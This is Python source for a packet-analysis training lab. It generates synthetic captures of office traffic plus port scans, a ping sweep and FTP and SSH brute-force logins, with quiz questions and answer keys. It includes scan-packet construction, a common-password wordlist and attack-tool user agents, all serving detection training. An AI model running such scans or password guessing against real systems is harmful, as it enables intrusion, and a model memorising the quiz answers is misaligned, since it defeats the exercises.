"""Packet Lab scenarios: each one builds a capture (normal background traffic + one story) and the questions about it.

Addresses follow the SOC mode's Kestrel Logistics network. The internet side only uses documentation ranges
(203.0.113.0/24, 198.51.100.0/24, 192.0.2.0/24) and invented domains, so nothing in a capture points at a real system.
Every "file" carried in a capture is a harmless text stub with a training marker - never a working program.
"""
import base64
import hashlib
import random
import string

from .. import world as W
from core.pkt import net as N

DNS_SRV = W.SERVERS["DNS01"]["ip"]
GW = "10.20.0.1"
GW_MAC = N.mac_for(GW, N.ROUTER_OUI)
T_BASE = 1795010400.0      # 2026-11-18 14:00 UTC

BENIGN_SITES = {
    "outlook.office365.com": "198.51.100.21", "login.microsoftonline.com": "198.51.100.22", "teams.microsoft.com": "198.51.100.23",
    "www.google.com": "198.51.100.40", "update.microsoft.com": "198.51.100.24", "maps.googleapis.com": "198.51.100.41",
    "www.fedex.com": "198.51.100.60", "www.ups.com": "198.51.100.61", "api.weather.gov": "198.51.100.70", "zoom.us": "198.51.100.80",
    "github.com": "198.51.100.90", "www.linkedin.com": "198.51.100.91", "salesforce.com": "198.51.100.95", "docusign.net": "198.51.100.96",
    "ocsp.digicert.com": "198.51.100.97", "cdn.jsdelivr.net": "198.51.100.98",
}
INTRANET = "dispatch.kestrel.local"
TRAINING_MARK = "SECURITY SIMULATOR TRAINING FILE - harmless text, not a program."
TOOL_UA = {"sqlmap": "sqlmap/1.8.3#stable (https://sqlmap.org)", "curl": "curl/8.4.0", "python": "python-requests/2.31.0",
           "nikto": "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)", "ps": "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.4648"}


def ws_ips():
    return [h["ip"] for h in W.WORKSTATIONS.values()]


def host_of(ip):
    return W.IP2HOST.get(ip, ip)


def rand_label(rng, n):
    return "".join(rng.choice(string.ascii_lowercase) for _ in range(n))


def evil_domain(rng):
    return rng.choice(["cdn", "sync", "update", "telemetry", "static", "img", "api"]) + "-" + rand_label(rng, 5) + rng.choice([".top", ".xyz", ".info", ".click"])


def ext_ip(rng):
    return rng.choice(W.POOL_INTERNET)


class Ctx:
    """Building state for one capture."""

    def __init__(self, seed, level=1):
        self.rng = random.Random(seed)
        self.seed = seed
        self.level = level
        self.t0 = T_BASE + self.rng.randint(0, 86400 * 4)
        self.cap = N.Capture(self.rng, self.t0, GW_MAC)
        self.cap.macs[GW] = GW_MAC
        self.dns_ids = set()
        self.ports = {}
        self.resolved = {}

    def eport(self, ip):
        p = self.ports.get(ip, self.rng.randint(49800, 60000))
        self.ports[ip] = p + self.rng.randint(1, 3)
        return p

    def qid(self):
        q = self.rng.randint(1, 0xFFFF)
        while q in self.dns_ids:
            q = self.rng.randint(1, 0xFFFF)
        self.dns_ids.add(q)
        return q

    def resolve(self, t, client, name, ips, qtype="A", rcode=0, cname=None, ttl=300):
        q = self.qid()
        sp = self.eport(client)
        self.cap.udp(t, client, sp, DNS_SRV, 53, N.dns_query(q, name, qtype))
        ans = []
        if cname:
            ans.append(("CNAME", cname, ttl))
        for ip in ([ips] if isinstance(ips, str) else ips or []):
            ans.append((qtype, ip, ttl if qtype != "TXT" else 0))
        self.cap.udp(t + self.rng.uniform(0.0008, 0.03), DNS_SRV, 53, client, sp, N.dns_response(q, name, qtype, ans, rcode=rcode))
        return t + 0.03

    def tls_visit(self, t, client, site, ip=None, kb_down=None, resolve=True):
        ip = ip or BENIGN_SITES.get(site) or ext_ip(self.rng)
        if resolve:
            t = self.resolve(t, client, site, ip)
        f = self.cap.tcp(client, self.eport(client), ip, 443, t)
        f.handshake()
        f.send_chunks([N.tls_client_hello(self.rng, site)])
        f.send_chunks([N.tls_server_hello(self.rng)], False)
        f.send_chunks([N.tls_app_data(self.rng, self.rng.randint(80, 600))])
        down = kb_down if kb_down is not None else self.rng.randint(1, 6)
        f.send_chunks([N.tls_app_data(self.rng, self.rng.randint(700, 1380)) for _ in range(max(1, down))], False)
        if self.rng.random() < 0.7:
            f.close()
        return f.t

    def http(self, t, client, host, ip, method, uri, resp_code=200, body=b"", resp_body=b"", ctype="text/html; charset=UTF-8", ua=None,
             server="nginx", extra=None, resp_extra=None, think=0.04, resolve=True, port=80, close=True, flow=None):
        if resolve:
            t = self.resolve(t, client, host, ip)
        f = flow or self.cap.tcp(client, self.eport(client), ip, port, t)
        if not flow:
            f.handshake()
        else:
            f.t = max(f.t, t)
        req_extra = dict(extra or {})
        if body and "Content-Type" not in req_extra:
            req_extra["Content-Type"] = "application/x-www-form-urlencoded"
        f.exchange(N.http_request(method, host, uri, ua or self.rng.choice(W.UA_NORMAL[:1] + W.UA_NORMAL[3:4]), req_extra, body),
                   N.http_response(resp_code, resp_body, ctype, server, resp_extra), think=think)
        if close:
            f.close()
        return f


# ================================================================================ background traffic
def noise(c, t0, dur, hosts=5, rate=1.0, include=None):
    """Ordinary office traffic: DNS + HTTPS browsing, intranet HTTP, NTP, ARP, the odd ping and DHCP renewal."""
    rng = c.rng
    pool = [ip for ip in ws_ips() if not include or ip not in include]
    users = rng.sample(pool, min(hosts, len(pool)))
    for u in users:
        t = t0 + rng.uniform(0, 8)
        while t < t0 + dur:
            r = rng.random()
            if r < 0.62:
                t = c.tls_visit(t, u, rng.choice(list(BENIGN_SITES)))
            elif r < 0.82:
                body = ('{"routes": [' + ",".join(f'{{"id": {rng.randint(1000, 9999)}, "stop": "{rng.choice(["Houston", "Beaumont", "Galveston", "Dallas"])}"}}'
                                                     for _ in range(rng.randint(2, 6))) + "]}").encode()
                c.http(t, u, INTRANET, W.SERVERS["APP01"]["ip"], "GET", f"/api/routes?depot={rng.randint(1, 9)}", 200, resp_body=body,
                       ctype="application/json", server="Microsoft-IIS/10.0", resolve=rng.random() < 0.3)
                t += 0.2
            elif r < 0.9:
                site = rng.choice(list(BENIGN_SITES))
                c.resolve(t, u, site, BENIGN_SITES[site])
            else:
                t = c.tls_visit(t, u, rng.choice(list(BENIGN_SITES)), resolve=False)
            t += rng.expovariate(1 / max(2.0, 9.0 / rate))
    # NTP, ARP and pings from infrastructure
    t = t0 + rng.uniform(1, 20)
    while t < t0 + dur:
        u = rng.choice(users)
        c.cap.udp(t, u, 123, W.SERVERS["DC01"]["ip"], 123, N.ntp_msg(rng, 3))
        c.cap.udp(t + 0.0006, W.SERVERS["DC01"]["ip"], 123, u, 123, N.ntp_msg(rng, 4))
        t += rng.uniform(40, 90)
    t = t0 + rng.uniform(0, 15)
    while t < t0 + dur:
        u = rng.choice(users)
        c.cap.arp(t, 1, N.mac_for(u), u, "00:00:00:00:00:00", GW)
        c.cap.arp(t + 0.0004, 2, GW_MAC, GW, N.mac_for(u), u)
        t += rng.uniform(25, 70)
    t = t0 + rng.uniform(3, 30)
    mon = W.SERVERS["SCCM01"]["ip"]
    seq = 1
    while t < t0 + dur:
        tgt = rng.choice([W.SERVERS[s]["ip"] for s in ("DC01", "DB01", "FS01", "APP01")])
        c.cap.icmp(t, mon, tgt, 8, ident=1, seq=seq)
        c.cap.icmp(t + 0.0003, tgt, mon, 0, ident=1, seq=seq)
        seq += 1
        t += rng.uniform(15, 45)
    return users


# ================================================================================ question helper
def Q(qid, text, kind, answer, hints=(), explain="", flt=None, field=None, verify="value", choices=None, tol=0, pts=10):
    if verify == "value" and not field:
        verify = None
    return {"id": qid, "q": text, "kind": kind, "answer": answer if isinstance(answer, list) else [answer], "hints": list(hints),
            "explain": explain, "filter": flt, "field": field, "verify": verify if flt else None, "choices": choices, "tol": tol, "pts": pts}


def VERDICT(answer, extra_choices=None, explain=""):
    ch = extra_choices or ["Port scan", "Brute-force login", "Malware download", "Command-and-control beaconing", "Data exfiltration",
                           "Man-in-the-middle (ARP spoofing)", "Normal traffic - nothing malicious"]
    if answer not in ch:
        ch = ch + [answer]
    return Q("verdict", "What best describes the suspicious activity in this capture?", "choice", answer, explain=explain, choices=ch,
             hints=["Look at what is unusual: lots of short connections? one host talking to many ports? regular timing? big uploads?"])


def finish(c, sid, title, brief, questions, tags, cat, level, truth=None):
    frames = c.cap.sorted_frames()
    return {"id": sid, "title": title, "brief": brief, "questions": questions, "tags": tags, "cat": cat, "level": level, "frames": frames,
            "truth": truth or {}, "name": f"{sid}-{c.seed}.pcap"}


# ================================================================================ scenarios
def sc_orientation(seed, level=1):
    """Normal traffic only - learn the panes, the packet list and basic filters."""
    c = Ctx(seed, level)
    users = noise(c, c.t0, 90 + 30 * level, hosts=3 + level, rate=1.0)
    star = users[0]
    c.tls_visit(c.t0 + 45, star, "github.com")
    qs = [
        Q("count", "How many packets are in this capture in total?", "int", "__COUNT__",
          ["Look at the status bar at the bottom: 'Packets: N'."], "The status bar shows Packets (total) and Displayed (after a filter)."),
        Q("dns_srv", "Every workstation sends its DNS questions to the same server. What is its IP address?", "ip", DNS_SRV,
          ["Filter: dns", "Look at the Destination column of the 'Standard query' packets."], "Filter dns: all queries go to DNS01.",
          flt="dns.flags.response == 0", field="ip.dst"),
        Q("gh", f"{star} visited github.com over HTTPS. What IP address did DNS return for github.com?", "ip", BENIGN_SITES["github.com"],
          ["Filter: dns.qry.name == \"github.com\"", "Open the response and expand Answers."],
          "The DNS response's Answers section holds the A record.", flt='dns.qry.name == "github.com" && dns.flags.response == 1', field="dns.a"),
        Q("tls_sni", "When a browser starts HTTPS it says which site it wants, in clear text, in the Client Hello (the SNI). "
          "Which field name holds it?", "choice", "tls.handshake.extensions_server_name",
          choices=["tls.handshake.extensions_server_name", "http.host", "dns.qry.name", "tls.app_data"],
          explain="SNI = Server Name Indication: tls.handshake.extensions_server_name. HTTPS hides the page, not the site name."),
    ]
    return finish(c, "orientation", "A normal afternoon", "A five-minute sample from the office switch. Nothing is wrong - get comfortable "
                  "with the three panes, the status bar and your first filters.", qs, ["basics"], "Basics", level)


def sc_handshake(seed, level=1):
    c = Ctx(seed, level)
    users = noise(c, c.t0, 60, hosts=2)
    cl = users[0]
    srv = W.SERVERS["WEB01"]["ip"]
    t = c.t0 + 20
    f = c.cap.tcp(cl, c.eport(cl), srv, 443, t)
    f.handshake()
    f.send_chunks([N.tls_client_hello(c.rng, "track.kestrellogistics.example")])
    f.send_chunks([N.tls_server_hello(c.rng)], False)
    f.send_chunks([N.tls_app_data(c.rng, 400)])
    f.send_chunks([N.tls_app_data(c.rng, 1200), N.tls_app_data(c.rng, 800)], False)
    f.close()
    port = f.cp
    closed_port = c.rng.choice([8443, 8080, 3389])
    g = c.cap.tcp(cl, c.eport(cl), srv, closed_port, f.t + 2)
    g.handshake(refuse=True)
    qs = [
        Q("cport", f"{cl} opened an HTTPS connection to WEB01 ({srv}). Which source port did the client use?", "int", port,
          [f"Filter: ip.addr == {srv} && tcp.port == 443", "Find the first packet with [SYN] - its Source Port is the client's port."],
          "Clients pick a random high 'ephemeral' port; the server listens on a well-known port (443).",
          flt=f"ip.src == {cl} && ip.dst == {srv} && tcp.flags == 0x002 && tcp.dstport == 443", field="tcp.srcport"),
        Q("synack", "The three-way handshake is SYN → SYN, ACK → ACK. Which TCP flags does the SERVER send in the second packet?", "choice", "SYN, ACK",
          choices=["SYN", "SYN, ACK", "ACK", "RST, ACK"], explain="SYN (client) → SYN, ACK (server) → ACK (client). Filter tcp.flags == 0x012 finds SYN-ACKs."),
        Q("relseq", "In the client's final ACK of the handshake, what relative Sequence Number does Wireshark show?", "int", 1,
          ["Wireshark shows sequence numbers relative to the first one, which counts as 0.", "The SYN 'uses up' one number."],
          "The SYN consumes sequence number 0, so the next byte the client sends is 1."),
        Q("refused", f"The client also tried port {closed_port} on WEB01. What did the server reply with?", "choice", "RST, ACK",
          choices=["SYN, ACK", "RST, ACK", "FIN, ACK", "No reply"], flt=f"tcp.port == {closed_port}",
          explain="RST, ACK to a SYN means 'nothing is listening on that port' - the port is CLOSED. No reply at all usually means FILTERED by a firewall."),
        Q("refused_port", "Which filter shows only TCP reset packets?", "choice", "tcp.flags.reset == 1",
          choices=["tcp.flags.reset == 1", "tcp.flags.reset", "tcp.rst", "tcp.flags == RST"],
          explain="tcp.flags.reset on its own is TRUE FOR EVERY TCP packet (the field exists, set or not). Compare it: tcp.flags.reset == 1."),
    ]
    return finish(c, "handshake", "Three-way handshake", "Watch one TCP connection open, carry data and close - and one that gets refused.",
                  qs, ["tcp"], "Basics", level)


def sc_dns(seed, level=1):
    c = Ctx(seed, level)
    users = noise(c, c.t0, 120, hosts=4)
    u = users[1]
    t = c.t0 + 30
    typo = c.rng.choice(["outlok.office365.com", "kestrel-payrol.example", "teams.microsfot.com"])
    t = c.resolve(t, u, typo, None, rcode=3)
    mx_dom = "kestrellogistics.example"
    c.resolve(t + 3, u, mx_dom, "mail.kestrellogistics.example", qtype="MX")
    cname_site = "www.fedex.com"
    c.resolve(t + 6, u, cname_site, BENIGN_SITES[cname_site], cname="www.fedex.com.edgekey.example")
    qs = [
        Q("nx", "One lookup failed because the name doesn't exist (NXDOMAIN). Which name was it?", "text", typo,
          ["Failed lookups have reply code 3 (No such name).", "Filter: dns.flags.rcode == 3"],
          "dns.flags.rcode == 3 shows NXDOMAIN answers - typos, dead domains, or malware trying random domains (DGA).",
          flt="dns.flags.rcode == 3", field="dns.qry.name"),
        Q("nx_host", "Which host asked for that name?", "ip", u, ["The query and the response share the same Transaction ID."],
          flt=f'dns.qry.name == "{typo}" && dns.flags.response == 0', field="ip.src"),
        Q("mx", f"Which mail server does the MX record for {mx_dom} point to?", "text", "mail.kestrellogistics.example",
          ["Filter: dns.qry.type == 15 (MX)"], flt="dns.qry.type == 15 && dns.flags.response == 1", field="dns.mx.mail_exchange"),
        Q("cname", f"{cname_site} is an alias. What is the CNAME target?", "text", "www.fedex.com.edgekey.example",
          ["Filter: dns.cname"], flt="dns.cname", field="dns.cname"),
        Q("port", "Which UDP port do DNS servers listen on?", "int", 53, explain="DNS = UDP 53 (and TCP 53 for big answers and zone transfers)."),
    ]
    return finish(c, "dns", "Reading DNS", "Queries and answers: A, MX, CNAME and a lookup that failed.", qs, ["dns"], "Basics", level)


def sc_http(seed, level=1):
    c = Ctx(seed, level)
    users = noise(c, c.t0, 90, hosts=3)
    u = users[0]
    srv_ip = W.SERVERS["WEB01"]["ip"]
    host = "track.kestrellogistics.example"
    ship = c.rng.randint(100000, 999999)
    t = c.t0 + 25
    page = f"<html><head><title>Shipment KL{ship}</title></head><body><h1>Out for delivery</h1></body></html>".encode()
    f = c.http(t, u, host, srv_ip, "GET", f"/track?id=KL{ship}", 200, resp_body=page, server="Apache/2.4.58 (Ubuntu)")
    c.http(f.t + 1, u, host, srv_ip, "GET", "/admin/", 403, resp_body=b"<h1>Forbidden</h1>", server="Apache/2.4.58 (Ubuntu)", resolve=False)
    c.http(f.t + 2, u, host, srv_ip, "GET", "/old-page.html", 404, resp_body=b"<h1>Not Found</h1>", server="Apache/2.4.58 (Ubuntu)", resolve=False)
    qs = [
        Q("uri", "Which shipment ID did the user look up?", "text", f"KL{ship}", ["Filter: http.request", "Look at the Info column (GET ...)."],
          flt="http.request.method == \"GET\" && http.request.uri contains \"track\"", field="http.request.uri", verify="contains"),
        Q("server", "Which web server software answered (the Server header)?", "text", ["Apache/2.4.58 (Ubuntu)", "Apache/2.4.58", "Apache"],
          ["Open an HTTP response and expand Hypertext Transfer Protocol."], flt="http.response", field="http.server"),
        Q("forbidden", "Which path returned 403 Forbidden?", "text", ["/admin/", "/admin"], ["Filter: http.response.code == 403",
                                                                                           "The response doesn't show the path - check the request just before it, or the [Request URI] line."],
          flt="http.response.code == 403", field="http.response_for.uri"),
        Q("codes", "Which filter shows every HTTP error response (400 and above)?", "choice", "http.response.code >= 400",
          choices=["http.response.code >= 400", "http.response >= 400", "http.error", "http.response.code == 4xx"],
          explain="Status codes: 2xx success, 3xx redirect, 4xx client error (401/403 denied, 404 missing), 5xx server error."),
    ]
    return finish(c, "http", "Reading HTTP", "Plain HTTP shows everything: the page asked for, the answer, headers and status codes.",
                  qs, ["http"], "Basics", level)


def sc_port_scan(seed, level=1, variant=None):
    c = Ctx(seed, level)
    rng = c.rng
    variant = variant or rng.choice(["syn", "syn", "connect", "xmas"])
    attacker = rng.choice(ws_ips())
    users = noise(c, c.t0, 120, hosts=3 + level, include=[attacker])
    target = rng.choice([W.SERVERS[s]["ip"] for s in ("FS01", "APP01", "DB01", "WEB01")])
    open_ports = sorted(rng.sample([22, 80, 135, 139, 443, 445, 1433, 3306, 3389, 5985, 8080], rng.randint(3, 5)))
    scan_ports = sorted(set(open_ports) | set(rng.sample(range(1, 1025), 60 + 40 * level)) | {21, 23, 25, 53, 110, 143, 993, 8443})
    rng.shuffle(scan_ports)
    filtered = set(rng.sample([p for p in scan_ports if p not in open_ports], 5)) if level >= 2 else set()
    t = c.t0 + 40
    sport = rng.randint(40000, 65000)
    for p in scan_ports:
        if variant == "syn":
            c.cap.raw_tcp(t, attacker, sport, target, p, rng.randint(1, 2 ** 31), 0, N.F_SYN, win=1024, opts=b"\x02\x04\x05\xb4")
            if p in filtered:
                pass
            elif p in open_ports:
                isn = rng.randint(1, 2 ** 31)
                c.cap.raw_tcp(t + 0.0004, target, p, attacker, sport, isn, 0, N.F_SYN | N.F_ACK, win=65535, opts=b"\x02\x04\x05\xb4")
                c.cap.raw_tcp(t + 0.0006, attacker, sport, target, p, 0, 0, N.F_RST, win=0)
            else:
                c.cap.raw_tcp(t + 0.0003, target, p, attacker, sport, 0, 1, N.F_RST | N.F_ACK, win=0)
        elif variant == "xmas":
            c.cap.raw_tcp(t, attacker, sport, target, p, rng.randint(1, 2 ** 31), 0, N.F_FIN | N.F_PSH | N.F_URG, win=1024)
            if p not in open_ports and p not in filtered:
                c.cap.raw_tcp(t + 0.0003, target, p, attacker, sport, 0, 0, N.F_RST | N.F_ACK, win=0)
        else:
            f = c.cap.tcp(attacker, c.eport(attacker), target, p, t)
            if p in filtered:
                f.handshake(no_answer=True)
            elif p in open_ports:
                f.handshake()
                f.reset(True)
            else:
                f.handshake(refuse=True)
        t += rng.uniform(0.002, 0.02)
    sname = {"syn": "SYN (half-open) scan", "connect": "TCP connect (full handshake) scan", "xmas": "Xmas scan (FIN, PSH, URG)"}[variant]
    open_filter = {"syn": f"ip.src == {target} && ip.dst == {attacker} && tcp.flags == 0x012",
                   "connect": f"ip.src == {target} && ip.dst == {attacker} && tcp.flags == 0x012",
                   "xmas": None}[variant]
    qs = [
        Q("attacker", "Which IP address is scanning?", "ip", attacker,
          ["Statistics → Conversations → IPv4: one pair with hundreds of packets.", "Or filter tcp.flags.syn == 1 && tcp.flags.ack == 0 and look at the Source column."],
          flt=f"ip.dst == {target} && tcp.dstport in {{21, 23, 25}}", field="ip.src"),
        Q("target", "Which IP address is being scanned?", "ip", target, flt=f"ip.src == {attacker} && tcp.dstport == 21", field="ip.dst"),
        Q("ports_total", "How many different ports did the scanner try?", "int", len(scan_ports),
          ["Filter the scanner's first packet to each port and read 'Displayed' in the status bar.",
           f"Try: ip.src == {attacker} && ip.dst == {target} && " + ("tcp.flags.syn == 1" if variant != "xmas" else "tcp.flags == 0x029")],
          flt=f"ip.src == {attacker} && ip.dst == {target} && " + ("tcp.flags == 0x002" if variant != "xmas" else "tcp.flags == 0x029"), verify="count"),
    ]
    if variant == "xmas":
        qs.append(Q("open", "In an Xmas scan, open ports DON'T answer. Closed ports answer with RST. How many ports answered RST?", "int",
                    len(scan_ports) - len(open_ports) - len(filtered), [f"Filter: ip.src == {target} && tcp.flags.reset == 1"],
                    flt=f"ip.src == {target} && ip.dst == {attacker} && tcp.flags.reset == 1", verify="count"))
    else:
        qs.append(Q("open", "Which ports are OPEN on the target? (list them, separated by commas)", "list", open_ports,
                    ["Open ports answer the SYN with SYN, ACK.", f"Filter: {open_filter}", "Read the Source Port of each SYN, ACK."],
                    "Open = SYN, ACK back. Closed = RST, ACK back. Filtered = no answer at all.", flt=open_filter, field="tcp.srcport"))
    qs.append(Q("type", "What kind of scan is this?", "choice", sname,
                choices=["SYN (half-open) scan", "TCP connect (full handshake) scan", "Xmas scan (FIN, PSH, URG)", "UDP scan"],
                hints=["SYN scan: SYN → SYN,ACK → the scanner sends RST (never completes the handshake).",
                       "Connect scan: the full handshake completes, then the scanner closes it.", "Xmas: FIN+PSH+URG all set at once."],
                explain="nmap -sS = SYN scan (default as admin), -sT = connect scan, -sX = Xmas. Xmas/NULL/FIN scans rely on RFC 793 behaviour (closed ports reply RST)."))
    if level >= 2:
        qs.append(Q("filtered", "Some ports got no reply at all. What does that usually mean?", "choice", "Filtered by a firewall",
                    choices=["Filtered by a firewall", "Open", "Closed", "The scanner crashed"]))
    qs.append(VERDICT("Port scan", explain=f"{host_of(attacker)} probed {len(scan_ports)} ports on {host_of(target)} in a few seconds - reconnaissance."))
    return finish(c, "port_scan", "Something is knocking on every door", f"The IDS flagged 'possible port scan' against {host_of(target)}. Confirm it, "
                  "find who did it, what kind of scan it was and which ports answered.", qs, ["tcp", "recon"], "Reconnaissance", level,
                  {"attacker": attacker, "target": target, "open": open_ports, "variant": variant})


def sc_ping_sweep(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    attacker = rng.choice(ws_ips())
    noise(c, c.t0, 90, hosts=3, include=[attacker])
    net3 = "10.10.2"
    live = sorted(rng.sample(range(2, 60), rng.randint(4, 7)) + [20, 30, 40])
    live = sorted(set(live))
    t = c.t0 + 30
    ident = rng.randint(1, 60000)
    for i, h in enumerate(range(1, 61)):
        ip = f"{net3}.{h}"
        c.cap.icmp(t, attacker, ip, 8, ident=ident, seq=i + 1, payload=b"\x00" * 0)
        if h in live:
            c.cap.icmp(t + rng.uniform(0.0002, 0.0009), ip, attacker, 0, ident=ident, seq=i + 1, payload=b"\x00" * 0)
        t += rng.uniform(0.005, 0.03)
    qs = [
        Q("attacker", "Which host is sending the pings?", "ip", attacker, ["Filter: icmp.type == 8 (echo request)."], flt="icmp.type == 8 && icmp.ident == %d" % ident, field="ip.src"),
        Q("range", "Which /24 network is being swept? (e.g. 10.1.2.0/24)", "text", [f"{net3}.0/24", f"{net3}.0", f"{net3}.*"],
          ["Look at the Destination addresses of the echo requests."]),
        Q("alive", "How many hosts answered?", "int", len(live), ["Filter: icmp.type == 0 (echo reply) and read Displayed in the status bar."],
          "Each reply = a live host. Requests with no reply show '(no response found!)' in Info.", flt=f"icmp.type == 0 && ip.dst == {attacker} && icmp.ident == {ident}", verify="count"),
        Q("noresp", "Which filter shows the pings that never got an answer?", "choice", "icmp.no_resp",
          choices=["icmp.no_resp", "icmp.type == 3", "icmp.resp_in", "!icmp"],
          explain="Wireshark pairs requests with replies: icmp.resp_in on requests that got one, icmp.no_resp on those that didn't."),
        VERDICT("Ping sweep (host discovery)", ["Ping sweep (host discovery)", "Port scan", "Denial of service", "Normal traffic - nothing malicious"]),
    ]
    return finish(c, "ping_sweep", "Who's home?", "Many pings in a burst from a workstation. Work out what it was looking for.", qs, ["icmp", "recon"],
                  "Reconnaissance", level, {"attacker": attacker, "live": live})


def sc_ftp_brute(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    attacker = ext_ip(rng) if level >= 2 else rng.choice(ws_ips())
    noise(c, c.t0, 150, hosts=3, include=[attacker])
    srv = W.SERVERS["FS01"]["ip"]
    user = rng.choice(["ftpadmin", "backup", "jromero", "svc_ftp"])
    words = ["123456", "password", "Password1", "qwerty", "letmein", "Summer2026", "Kestrel123", "admin", "welcome1", "Passw0rd!", "changeme", "Houston1"]
    rng.shuffle(words)
    tries = 6 + 3 * level
    good = rng.choice(["Kestrel2026!", "Shipping#44", "Galveston99"])
    t = c.t0 + 30
    for i in range(tries):
        f = c.cap.tcp(attacker, c.eport(attacker), srv, 21, t)
        f.handshake()
        f.send(b"220 (vsFTPd 3.0.5)\r\n", False)
        f.send(f"USER {user}\r\n".encode())
        f.send(b"331 Please specify the password.\r\n", False)
        pw = words[i % len(words)] if i < tries - 1 else good
        f.send(f"PASS {pw}\r\n".encode())
        f.step(0.8 if i < tries - 1 else 0.05)
        if i < tries - 1:
            f.send(b"530 Login incorrect.\r\n", False)
            f.close(False)
            t = f.t + rng.uniform(0.3, 1.2)
            continue
        f.send(b"230 Login successful.\r\n", False)
        f.send(b"PASV\r\n")
        dp = rng.randint(40000, 50000)
        f.send(f"227 Entering Passive Mode (10,10,2,30,{dp // 256},{dp % 256}).\r\n".encode(), False)
        fname = rng.choice(["payroll_2026.csv", "customer_export.csv", "vendor_bank_details.xlsx"])
        f.send(f"RETR {fname}\r\n".encode())
        d = c.cap.tcp(attacker, c.eport(attacker), srv, dp, f.t + 0.01)
        d.handshake()
        f.t = d.t
        f.send(f"150 Opening BINARY mode data connection for {fname}.\r\n".encode(), False)
        content = (TRAINING_MARK + "\nname,department,amount\n" + "".join(f"Employee {k},Dept {k % 7},{rng.randint(30, 120)}000\n" for k in range(150))).encode()
        d.send(content, False)
        d.close(False)
        f.t = d.t
        f.send(b"226 Transfer complete.\r\n", False)
        f.send(b"QUIT\r\n")
        f.send(b"221 Goodbye.\r\n", False)
        f.close()
    qs = [
        Q("attacker", "Which IP address is guessing passwords?", "ip", attacker, ["Filter: ftp.response.code == 530 (login incorrect)."],
          flt="ftp.response.code == 530", field="ip.dst"),
        Q("user", "Which account is being attacked?", "text", user, ["Filter: ftp.request.command == \"USER\""], flt='ftp.request.command == "USER"', field="ftp.request.arg"),
        Q("fails", "How many FAILED logins are there?", "int", tries - 1, ["Count the 530 replies: filter ftp.response.code == 530, read Displayed."],
          flt="ftp.response.code == 530", verify="count"),
        Q("password", "The last guess worked. What is the password?", "text", good,
          ["Find the 230 Login successful reply, then look at the PASS command just before it.", "Or: ftp.request.command == \"PASS\" and look at the last one."],
          "FTP sends usernames and passwords in CLEAR TEXT - anyone on the path can read them. That is why SFTP/FTPS exist.",
          flt='ftp.request.command == "PASS"', field="ftp.request.arg"),
        Q("file", "After logging in, which file did the attacker download?", "text", fname, ["Filter: ftp.request.command == \"RETR\""],
          flt='ftp.request.command == "RETR"', field="ftp.request.arg"),
        Q("export", "Use File → Export Objects → FTP-DATA (or Follow TCP Stream on the data connection). What is written on the first line of the file?", "text",
          [TRAINING_MARK, TRAINING_MARK.rstrip(".")], ["Follow the TCP stream of the data connection (the one to the high port from the 227 reply)."]),
        VERDICT("Brute-force login", explain="Repeated USER/PASS → 530, then 230 success, then a file pulled out."),
    ]
    return finish(c, "ftp_brute", "Knock knock, it's FTP", f"FS01's FTP service logged a burst of failed logins. Find out if anyone got in and what they took.",
                  qs, ["ftp", "creds"], "Credential attacks", level, {"attacker": attacker, "password": good, "file": fname})


def sc_ssh_brute(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    attacker = ext_ip(rng)
    noise(c, c.t0, 150, hosts=3)
    srv = W.SERVERS["WEB01"]["ip"]
    tries = 12 + 6 * level
    t = c.t0 + 20
    success_stream = None
    banner_c = rng.choice([b"SSH-2.0-libssh_0.9.6", b"SSH-2.0-Go", b"SSH-2.0-paramiko_3.4.0"])
    banner_s = b"SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10"
    for i in range(tries):
        f = c.cap.tcp(attacker, c.eport(attacker), srv, 22, t)
        f.handshake()
        f.send_chunks([banner_c + b"\r\n"])
        f.send_chunks([banner_s + b"\r\n"], False)
        f.send_chunks([N.ssh_kexinit(rng)])
        f.send_chunks([N.ssh_kexinit(rng, True)], False)
        f.send_chunks([N.ssh_ecdh_init(rng)])
        f.send_chunks([N.ssh_ecdh_reply(rng)], False)
        f.send_chunks([N.ssh_newkeys(rng)])
        f.send_chunks([N.ssh_encrypted(rng, 52), N.ssh_encrypted(rng, 68)])
        f.send_chunks([N.ssh_encrypted(rng, 52)], False)
        last = i == tries - 1
        for _ in range(3 if not last else 1):
            f.send_chunks([N.ssh_encrypted(rng, 116)])
            f.step(rng.uniform(1.5, 2.6))
            f.send_chunks([N.ssh_encrypted(rng, 36)], False)
        if last:
            success_stream = f
            for _ in range(25):
                f.send_chunks([N.ssh_encrypted(rng, rng.choice([36, 52, 68]))])
                f.step(rng.uniform(0.3, 2.0))
                f.send_chunks([N.ssh_encrypted(rng, rng.randint(60, 1300))], False)
            f.close()
        else:
            f.close(False)
        t = f.t + rng.uniform(0.2, 0.9)
    qs = [
        Q("attacker", "Which IP address is attacking SSH?", "ip", attacker, ["Statistics → Conversations → TCP, sort by Address A, or filter tcp.dstport == 22."],
          flt="tcp.dstport == 22 && tcp.flags == 0x002", field="ip.src"),
        Q("conns", "How many SSH connections did it open?", "int", tries, ["Count the SYNs: tcp.dstport == 22 && tcp.flags == 0x002"],
          flt=f"ip.src == {attacker} && tcp.dstport == 22 && tcp.flags == 0x002", verify="count"),
        Q("client", "Which SSH client software does the attacker use? (its banner)", "text", [banner_c.decode(), banner_c.decode()[8:]],
          ["Filter: ssh.protocol"], "Scripts and libraries (libssh, paramiko, Go) instead of OpenSSH/PuTTY are a strong hint of automation.",
          flt=f"ssh.protocol && ip.src == {attacker}", field="ssh.protocol"),
        Q("pw", "Can you read the passwords being tried?", "choice", "No - SSH is encrypted after the key exchange",
          choices=["No - SSH is encrypted after the key exchange", "Yes - in the Key Exchange Init", "Yes - Follow TCP Stream shows them"]),
        Q("success", "One connection is very different - it stayed open and kept exchanging data (likely a successful login). What is its tcp.stream number?", "int",
          "__STREAM__", ["Statistics → Conversations → TCP: sort by Duration or Bytes.", "The odd one out is much longer and bigger."],
          "Failed SSH logins look identical (same size, short). A success becomes a long, two-way interactive session."),
        VERDICT("Brute-force login"),
    ]
    out = finish(c, "ssh_brute", "Hammering on SSH", "Hundreds of auth failures on WEB01's sshd. The packets can't show passwords - what CAN they tell you?",
                 qs, ["ssh", "creds"], "Credential attacks", level, {"attacker": attacker})
    out["_success_port"] = success_stream.cp
    return out
